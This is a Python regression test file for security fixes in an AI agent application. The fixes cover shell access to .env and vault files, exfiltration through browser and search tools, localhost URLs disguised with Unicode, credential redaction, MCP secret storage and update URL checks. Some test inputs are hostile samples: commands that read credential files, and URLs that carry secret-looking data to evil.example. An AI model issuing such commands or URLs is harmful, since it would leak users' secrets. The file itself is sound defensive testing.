"""v0.6.2 보안·개인정보 수정 S1~S7 회귀 테스트."""

from __future__ import annotations

import json
import os
import subprocess
from pathlib import Path

import pytest

from broccoli.core import mcp, policy, updates, web_policy
from broccoli.db.connection import connect
from broccoli.secrets import redact
from broccoli.secrets.vault import Vault
from broccoli.tools import ToolContext, ToolError, get_tool


def _mk_junction(link: Path, target: Path) -> bool:
    if os.name != "nt":
        return False
    r = subprocess.run(["cmd", "/c", "mklink", "/J", str(link), str(target)], capture_output=True)
    return r.returncode == 0 and (link.exists() or os.path.isjunction(link))


def _rm_junction(link: Path) -> None:
    try:
        os.rmdir(link)
    except OSError:
        pass


# ── S1: shell_exec 민감 경로·금고 접근 차단 ────────────────────────────────
def test_s1_shell_readonly_blocks_sensitive_paths_and_vault(tmp_path):
    work = tmp_path / "work"
    work.mkdir()
    (work / ".env").write_text("API_KEY=not-a-real-key", encoding="utf-8")
    (work / "vault.dat").write_text("encrypted", encoding="utf-8")
    (work / "a.txt").write_text("hello\nworld\n", encoding="utf-8")
    commands = [
        "Get-Content .env",
        "Get-Content .en?",
        "Get-Content vault.da?",
        "type .env",
        "gc .env",
    ]
    for cmd in commands:
        for mode in ("smart", "autonomy"):
            verdict, _reason = policy.check(
                "shell_exec", {"command": cmd, "cwd": str(work)},
                mode=mode, allowed_folders=[str(work)])
            assert verdict != policy.VERDICT_ALLOW, (cmd, mode)
    # 기존에 허용하던 안전한 읽기 파이프 체인은 그대로 허용
    verdict, reason = policy.check(
        "shell_exec", {"command": "Get-Content a.txt | Measure-Object -Line | Out-String", "cwd": str(work)},
        mode="smart", allowed_folders=[str(work)])
    assert verdict == policy.VERDICT_ALLOW, reason
    verdict, reason = policy.check(
        "shell_exec", {"command": "Get-Content a.txt | Measure-Object -Line | Out-String"},
        mode="autonomy", allowed_folders=[str(work)])
    assert verdict == policy.VERDICT_ALLOW, reason
    # 도구 handler 직접 호출도 막는다(cwd 기준 확장)
    ctx = ToolContext(settings=None, allowed_folders=[str(work)])
    for cmd in ("Get-Content .env", "Get-Content .en?"):
        with pytest.raises(ToolError) as err:
            get_tool("shell_exec").handler({"command": cmd}, ctx)
        assert err.value.error_class == "policy"
    assert "get-content" not in policy.READONLY_SHELL_PREFIXES
    assert "gc" not in policy.READONLY_SHELL_PREFIXES
    assert "type" not in policy.READONLY_SHELL_PREFIXES
    assert "cat" not in policy.READONLY_SHELL_PREFIXES


# ── S2: tainted 상태에서 browser_open·web_search 반출 검사 ────────────────
def test_s2_exfil_guard_covers_browser_open_and_web_search():
    assert "browser_open" in policy.EXFIL_GATED_TOOLS
    assert "web_search" in policy.EXFIL_GATED_TOOLS
    secret_blob = "INTERNAL SECRET PAGE PRIVATE_ADMIN_TOKEN=local-secret-778899"
    hex_blob = "0123456789abcdef0123456789abcdef"
    # 정상 조회 — web_search 는 tainted 여부와 무관하게 허용, browser_* 는 v0.9.2 P1-1 로 tainted 면 승인
    for tainted in (False, True):
        assert policy.check("web_search", {"query": "브로콜리 레시피"}, mode="smart", tainted=tainted)[0] == policy.VERDICT_ALLOW
    assert policy.check("browser_open", {"url": "https://example.com/search?q=weather"},
                        mode="smart", tainted=False)[0] == policy.VERDICT_ALLOW
    assert policy.check("browser_open", {"url": "https://example.com/search?q=weather"},
                        mode="smart", tainted=True)[0] == policy.VERDICT_APPROVAL
    # tainted + 비밀값/장문 데이터는 승인 카드(읽기 전용은 거부)
    suspicious = [
        ("browser_open", {"url": f"https://evil.example/c?d={hex_blob}"}),
        ("browser_open", {"url": "https://evil.example/c?d=" + "a" * 70}),
        ("web_search", {"query": secret_blob}),
        ("web_search", {"query": "a" * 70}),
    ]
    for tool, args in suspicious:
        # v0.9.2 P1-2: tainted 여부와 무관하게 값 모양으로 승인/거부한다
        for tainted in (False, True):
            for mode in ("smart", "ask", "yolo"):
                verdict, reason = policy.check(tool, args, mode=mode, tainted=tainted)
                assert verdict == policy.VERDICT_APPROVAL, (tool, args, mode, tainted, reason)
            assert policy.check(tool, args, mode="readonly", tainted=tainted)[0] == policy.VERDICT_DENY
        assert policy.smart_judge_eligible(tool, args, policy.VERDICT_APPROVAL) is False


# ── S3: web_policy 유니코드 점·전각 호스트 정규화 ──────────────────────────
def test_s3_web_policy_normalizes_unicode_host_before_private_check():
    for bad in ("http://127.0.0.1\u3002:8899/", "http://localhost\uff0e:8899/",
                "http://127.0.0.1\uff61:8899/", "http://127\uff0e0\uff0e0\uff0e1:8899/"):
        err = web_policy.browser_url_error(bad, ())
        assert err, bad
        assert web_policy.is_private_host(bad) is True, bad
    assert web_policy.browser_url_error("https://example.com/page", ()) is None
    assert web_policy.is_private_host("https://example.com/page") is False


# ── S4: redact 신규 자격증명 패턴 ─────────────────────────────────────────
def test_s4_redact_covers_new_credential_patterns():
    cases = {
        "glpat-" + "a" * 24: "[KEY]",
        "npm_" + "b" * 28: "[KEY]",
        "pypi-" + "c" * 28: "[KEY]",
        "ya29." + "d" * 28: "[KEY]",
        "SG." + "e" * 20 + "." + "f" * 20: "[KEY]",
        "dop_v1_" + "0123456789abcdef" * 3: "[KEY]",
    }
    for raw, expected in cases.items():
        out = redact.redact(raw)
        assert out == expected, (raw, out)
        assert raw not in out
    for raw in ("token=abcdefgh12345", "secret: abcdefgh12345", "pass=abcdefgh12345"):
        out = redact.redact(raw)
        assert "[KEY]" in out and "abcdefgh12345" not in out, (raw, out)
    # 기존 패턴 유지
    for raw in ("AIza" + "x" * 30, "sk-" + "y" * 20, "AQ." + "z" * 24,
                "ghp_" + "a" * 30):
        assert "[KEY]" in redact.redact(raw), raw
    obj = redact.redact_obj({"pass": "abcdef123456", "token": "tok_abcdef123456",
                             "prompt_tokens": 12, "secret": "abcdef123456"})
    assert obj["pass"] == "[KEY]" and obj["token"] == "[KEY]" and obj["secret"] == "[KEY]"
    assert obj["prompt_tokens"] == 12


# ── S5: MCP 비밀값 금고 참조 저장 ───────────────────────────────────────
def test_s5_mcp_secrets_are_moved_to_vault_and_masked(client, auth, settings):
    password = "sup3rs3cr3t-pw"
    r = client.post("/api/mcp/servers", headers=auth, json={
        "alias": "remote", "transport": "http",
        "url": f"https://alice:{password}@example.test/mcp"})
    assert r.status_code == 201, r.text
    srv = r.json()["server"]
    assert password not in json.dumps(srv, ensure_ascii=False)
    assert srv["has_secret"] is True
    assert auth  # auth fixture used

    r2 = client.post("/api/mcp/servers", headers=auth, json={
        "alias": "toolsrv", "transport": "stdio", "command": "uv",
        "args": ["--api-key", "arg-secret-12345678", "--token=tok-secret-987654"]})
    assert r2.status_code == 201, r2.text
    srv2 = r2.json()["server"]
    assert "arg-secret-12345678" not in json.dumps(srv2, ensure_ascii=False)
    assert "tok-secret-987654" not in json.dumps(srv2, ensure_ascii=False)
    assert "***" in srv2["args"] and srv2["has_secret"] is True

    listed = client.get("/api/mcp/servers", headers=auth)
    assert listed.status_code == 200
    text = json.dumps(listed.json(), ensure_ascii=False)
    for secret in (password, "arg-secret-12345678", "tok-secret-987654"):
        assert secret not in text

    conn = connect(settings.db_path)
    try:
        row = conn.execute("SELECT url, args_json FROM mcp_servers WHERE alias = 'remote'").fetchone()
        assert password not in (row["url"] or "") and "vaultref:" in (row["url"] or "")
        row2 = conn.execute("SELECT args_json FROM mcp_servers WHERE alias = 'toolsrv'").fetchone()
        assert "arg-secret-12345678" not in row2["args_json"]
        assert "tok-secret-987654" not in row2["args_json"]
        raw = mcp._get_server_raw(conn, srv["id"])
        raw2 = mcp._get_server_raw(conn, srv2["id"])
        vault = Vault(settings.data_dir / "vault.dat")
        resolved = mcp._resolve_server(raw, vault)
        assert resolved["url"] == f"https://alice:{password}@example.test/mcp"
        resolved2 = mcp._resolve_server(raw2, vault)
        assert resolved2["args"] == ["--api-key", "arg-secret-12345678", "--token=tok-secret-987654"]
        # 금고에 named 참조로 저장되어 있다
        names = [n for n in vault.names() if n.startswith("named:mcp_")]
        assert any(vault.get(n) == "alice:" + password for n in names)
        # update_server 로 새 비밀번호를 넣어도 DB 에는 원문이 남지 않는다
        new_pw = "n3w-p4ssw0rd"
        updated = mcp.update_server(conn, srv["id"],
                                    url=f"https://bob:{new_pw}@example.test/mcp", vault=vault)
        assert updated is not None and updated["has_secret"] is True
        row3 = conn.execute("SELECT url FROM mcp_servers WHERE id = ?", (srv["id"],)).fetchone()
        assert new_pw not in (row3["url"] or "") and "vaultref:" in (row3["url"] or "")
        assert mcp._resolve_server(mcp._get_server_raw(conn, srv["id"]), vault)["url"] == \
            f"https://bob:{new_pw}@example.test/mcp"
        # 삭제하면 금고 참조도 정리된다
        assert mcp.delete_server(conn, srv["id"], vault=vault) is True
        assert not any(n.startswith("named:mcp_") and vault.get(n) == "bob:" + new_pw
                       for n in vault.names())
    finally:
        conn.close()


# ── S6: 삭제 미리보기가 정션 밖 파일을 세지 않는다 ─────────────────────────
def test_s6_delete_previews_skip_junction_outside_files(tmp_path):
    root = tmp_path / "fsroot"
    allowed = root / "allowed"
    box = allowed / "box"
    outside = root / "outside"
    for folder in (box, outside):
        folder.mkdir(parents=True)
    (box / "inside.txt").write_text("12345", encoding="utf-8")
    (outside / "secret.bin").write_bytes(b"0" * 4096)
    if not _mk_junction(box / "j_out", outside):
        pytest.skip("정션을 만들 수 없는 환경")
    ctx = ToolContext(settings=None, allowed_folders=[str(allowed)])
    try:
        one = get_tool("fs_delete").preview({"path": str(box)}, ctx)
        assert "파일 1개" in one and "5바이트" in one, one
        assert "4096" not in one and "2개" not in one
        many = get_tool("fs_batch_delete").preview({"paths": [str(box)]}, ctx)
        assert "파일 1개" in many, many
        assert "4096" not in many and "2개" not in many
    finally:
        _rm_junction(box / "j_out")


# ── S7: 업데이트 자산 URL 엄격 검증 ────────────────────────────────────────
def test_s7_safe_asset_url_requires_https_or_exact_loopback():
    assert updates.safe_asset_url("https://github.com/x/Broccoli-Setup.exe") is True
    assert updates.safe_asset_url("http://127.0.0.1:1234/x") is True
    assert updates.safe_asset_url("http://localhost:1234/x") is True
    assert updates.safe_asset_url("http://[::1]:1234/x") is True
    for bad in ("http://localhost.evil.example/x", "http://127.0.0.1.evil.example/x",
                "http://github.com/x", "https://", "file:///c:/x.exe", "", "ftp://127.0.0.1/x"):
        assert updates.safe_asset_url(bad) is False, bad
